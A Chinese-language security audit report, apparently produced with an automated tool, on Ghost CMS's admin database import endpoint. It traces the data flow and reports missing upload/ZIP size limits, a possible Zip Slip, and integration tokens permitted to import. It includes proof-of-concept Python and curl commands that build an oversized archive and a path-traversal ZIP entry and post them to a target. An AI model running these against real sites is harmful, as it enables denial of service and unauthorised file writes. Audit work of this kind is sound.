# 接口审计报告

## 1. 审计入口
- 审计函数：`api.db.importContent`
- 路由/URL：`POST /ghost/api/admin/db`
- 文件位置：
  - [ghost/core/core/server/web/api/endpoints/admin/routes.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/web/api/endpoints/admin/routes.js):241
  - [ghost/core/core/server/api/endpoints/db.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/api/endpoints/db.js):79
- 认证要求：`mw.authAdminApi`

## 2. 外部输入列表

| 输入点 | 参数名 | 来源位置 | 类型/格式 | 是否可控 | 备注 |
|---|---|---|---|---|---|
| 文件上传 | `importfile` | multipart/form-data | `.json` / `.zip` | 是 | 由 `multer` 接收到系统临时目录 |
| 文件内容 | 导入 JSON / ZIP 内文件 | `req.file.path` | JSON / ZIP 包 | 是 | 最终进入导入器 |
| ZIP 内部路径 | 压缩包条目名 | ZIP central directory | string | 是 | 进入解压与 glob 处理流程 |
| 认证上下文 | session / staff token / integration token | `mw.authAdminApi` | cookie / Authorization | 是 | integration token 允许 `db: ['GET','POST']` |
| 请求头 | multipart headers | HTTP headers | mixed | 是 | 参与上传解析 |

## 3. 数据流分析

1. 路由在 [ghost/core/core/server/web/api/endpoints/admin/routes.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/web/api/endpoints/admin/routes.js):241 定义，链路为：
   - `mw.authAdminApi`
   - `apiMw.upload.single('importfile')`
   - `apiMw.upload.validation({type: 'db'})`
   - `http(api.db.importContent)`
2. `mw.authAdminApi` 同样执行后台认证授权与 token allowlist 检查。`db` 在 integration token allowlist 中允许 `POST`，见 [ghost/core/core/server/web/api/endpoints/admin/middleware.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/web/api/endpoints/admin/middleware.js):50，因此 integration token 可以调用该导入接口。
3. `apiMw.upload.single('importfile')` 在 [ghost/core/core/server/web/api/middleware/upload.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/web/api/middleware/upload.js):58 使用 `multer({dest: os.tmpdir()})` 接收上传文件。这里没有看到 `limits.fileSize` 或 `limits.files` 之类的大小限制。
4. `apiMw.upload.validation({type:'db'})` 在同文件 :226 之后检查：
   - 文件存在
   - 扩展名在 `uploads.db.extensions` 中
   - MIME 在 `uploads.db.contentTypes` 中
   允许类型在 [ghost/core/core/shared/config/overrides.json](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/shared/config/overrides.json):74，包含 `.json` 与 `.zip`。
5. 控制器 [ghost/core/core/server/api/endpoints/db.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/api/endpoints/db.js):79 构造 `importTag` 和操作者邮箱，然后调用 `importer.importFromFile(frame.file, {user, importTag})`。
6. ImportManager 在 [ghost/core/core/server/data/importer/import-manager.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/data/importer/import-manager.js):494 的 `importFromFile()` 中，先同步完成 `loadFile(file)`，也就是：
   - 如果是 `.json` -> `processFile()` -> `JSONHandler.loadFile()` 解析 JSON
   - 如果是 `.zip` -> `processZip()` -> `extractZip()` 解压 -> `isValidZip()` -> `getFilesFromZip()` -> 各 handler 读取文件
7. `extractZip()` 在同文件 :216 调用 `@tryghost/zip` 的 `extract(filePath, tmpDir)` 解压到随机临时目录，然后对所有提取出的文件 `chmod 0644`。
8. ZIP 内容会经过 `glob.sync()` 全量扫描，并基于 handler 目录/扩展名选择处理器，见 :260 之后的 `getFilesFromZip()`、`getBaseDirectory()`、`processZip()`。
9. 如果不是 testing 环境，`importFromFile()` 在完成文件加载后会把实际导入工作丢给 jobManager，见同文件 :505。也就是说，大文件加载、ZIP 解压和目录扫描发生在请求路径上，而真正入库步骤可能异步执行。
10. 结构化数据最终交给 [ghost/core/core/server/data/importer/importers/data/data-importer.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/data/importer/importers/data/data-importer.js):47，在事务中跑多个 importer。该过程可创建/更新大量内容对象、标签、用户、newsletter、product、custom theme settings 等。

## 4. 漏洞列表

### 漏洞 1: 缺少上传大小与压缩内容规模限制，可能导致资源耗尽 / ZIP Bomb 型 DoS
- 结论：可能存在
- 漏洞等级：高
- 漏洞原理：
  该接口允许上传 `.zip` 与 `.json`，`multer` 初始化未设置文件大小限制；ZIP 路径下会在请求处理过程中先同步解压到临时目录，再对全部内容做 `glob.sync()` 遍历、`chmod` 和 handler 识别。如果攻击者上传超大 JSON、超大 ZIP 或压缩率极高的 ZIP Bomb，可在磁盘、CPU、内存或 inode 数量上造成显著压力，拖垮导入节点。
- 漏洞触发数据流：
  `POST /ghost/api/admin/db` -> `multer` 将大文件落到 `/tmp` -> `api.db.importContent` -> `ImportManager.importFromFile()` -> `processZip()` -> `extractZip()` 解压大量内容 -> `glob.sync()` 全目录扫描。
- 漏洞触发 URL 参数构造：
  ```http
  POST /ghost/api/admin/db HTTP/1.1
  Host: target
  Content-Type: multipart/form-data; boundary=...

  --... 
  Content-Disposition: form-data; name="importfile"; filename="bomb.zip"
  Content-Type: application/zip
  [zip bomb bytes]
  --...
  ```
- 漏洞利用脚本或命令行：
  生成极大稀疏文本后压缩：
  ```bash
  python3 - <<'PY'
  with open('/tmp/huge.json', 'w') as f:
      f.write('{"db":[{"data":{"posts":[{"title":"x","html":"' + ('A' * 50_000_000) + '"}]}}]}')
  PY
  zip -j /tmp/huge-import.zip /tmp/huge.json
  curl -i -X POST 'https://target/ghost/api/admin/db' \
    -H 'Authorization: Ghost INTEGRATION_OR_STAFF_TOKEN' \
    -F 'importfile=@/tmp/huge-import.zip;type=application/zip'
  ```
  若要验证 ZIP Bomb 路径，需在受控环境中构造高压缩比样本；不建议对真实环境执行。
- 影响：
  请求线程被阻塞、临时目录爆满、磁盘与 CPU 被消耗，严重时可能导致后台不可用。
- 利用前提：
  需要能调用后台导入接口的主体。代码上 integration token 允许 `POST /db`，因此不一定需要浏览器 session。
- 现有防护：
  扩展名与 MIME 检查；ZIP 结构检查；异步 job 仅覆盖后续导入步骤。
- 绕过/失败原因分析：
  这里不是“绕过校验”问题，而是校验本身没有体积与复杂度约束。

### 漏洞 2: ZIP 解压路径安全依赖外部库，存在 Zip Slip 待验证风险
- 结论：待验证
- 漏洞等级：中
- 漏洞原理：
  `extractZip()` 直接调用 `@tryghost/zip` 的 `extract(filePath, tmpDir)`。当前调用点没有在本地再次校验 ZIP entry 是否包含 `../`、绝对路径或符号链接等危险路径元素。如果底层解压库没有做充分防护，可能出现 Zip Slip，导致解压写出 `tmpDir` 之外。
- 漏洞触发数据流：
  恶意 ZIP entry name -> `POST /ghost/api/admin/db` -> `ImportManager.extractZip()` -> `extract(filePath, tmpDir)` -> 文件写入磁盘。
- 漏洞触发 URL 参数构造：
  ```http
  POST /ghost/api/admin/db HTTP/1.1
  Host: target
  Content-Type: multipart/form-data
  [携带含 ../ 路径条目的 zip]
  ```
- 漏洞利用脚本或命令行：
  需在受控实验环境中构造含目录穿越条目的 ZIP 并验证底层库行为。半成品 PoC：
  ```bash
  python3 - <<'PY'
  import zipfile
  z = zipfile.ZipFile('/tmp/zipslip.zip', 'w')
  z.writestr('../../../../tmp/ghost-slip-test.txt', 'owned')
  z.close()
  PY
  curl -i -X POST 'https://target/ghost/api/admin/db' \
    -H 'Authorization: Ghost TOKEN' \
    -F 'importfile=@/tmp/zipslip.zip;type=application/zip'
  ```
  该 PoC 仅用于验证，不应在非测试环境执行。
- 影响：
  若底层库不安全，可能导致任意文件覆盖或非授权写入。
- 利用前提：
  需要合法后台导入权限。
- 现有防护：
  本地代码只指定了目标目录，没有看到额外的路径归一化保护；真实防护能力取决于 `@tryghost/zip`。
- 绕过/失败原因分析：
  需要底层解压库不安全才成立；当前证据不足，因此保留为待验证。

### 漏洞 3: Integration token 允许调用内容导入接口，扩大高危运维面
- 结论：存在
- 漏洞等级：中
- 漏洞原理：
  `tokenPermissionCheck` 明确允许 `db: ['GET', 'POST']`，意味着 integration token 可以触发内容导入。导入接口是高影响运维能力，能够批量写入内容、配置、theme settings 等。如果 integration token 泄露，其危害显著高于普通内容写接口。
- 漏洞触发数据流：
  `Authorization: Ghost <integration token>` -> `mw.authAdminApi` -> `tokenPermissionCheck` 命中 `db: ['GET','POST']` -> `api.db.importContent`。
- 漏洞触发 URL 参数构造：
  ```http
  POST /ghost/api/admin/db HTTP/1.1
  Host: target
  Authorization: Ghost <integration-token>
  Content-Type: multipart/form-data
  ```
- 漏洞利用脚本或命令行：
  ```bash
  curl -i -X POST 'https://target/ghost/api/admin/db' \
    -H 'Authorization: Ghost INTEGRATION_TOKEN' \
    -F 'importfile=@./export.json;type=application/json'
  ```
- 影响：
  泄露的 integration token 可以被用于批量导入恶意内容、污染标签与设置、放大后续 XSS 或业务篡改。
- 利用前提：
  需要有效 integration token。
- 现有防护：
  需要 token 本身有效；接口仍受上传格式与 importer 结构限制。
- 绕过/失败原因分析：
  这不是绕过，而是当前权限模型直接允许的高危能力。

## 5. 待验证点
- 需要单独验证 `@tryghost/zip` 对 `../`、绝对路径、符号链接、硬链接和非常长文件名的处理。
- 需要验证 importer 对超大量 JSON 对象、深层嵌套数据和海量小文件 ZIP 的实际资源占用。
- 需要评估 integration token 拥有导入能力是否为产品设计预期。

## 6. 结论
这 3 个接口里，`POST /ghost/api/admin/db` 是明显的高风险入口。即使没有确认 Zip Slip，它至少已经表现出两个重要问题：一是请求路径上的大文件/ZIP 处理缺少规模限制，存在资源耗尽面；二是 integration token 被允许调用导入接口，扩大了高危运维能力的暴露面。这个接口应被优先列入后续深审与实际 PoC 验证范围。
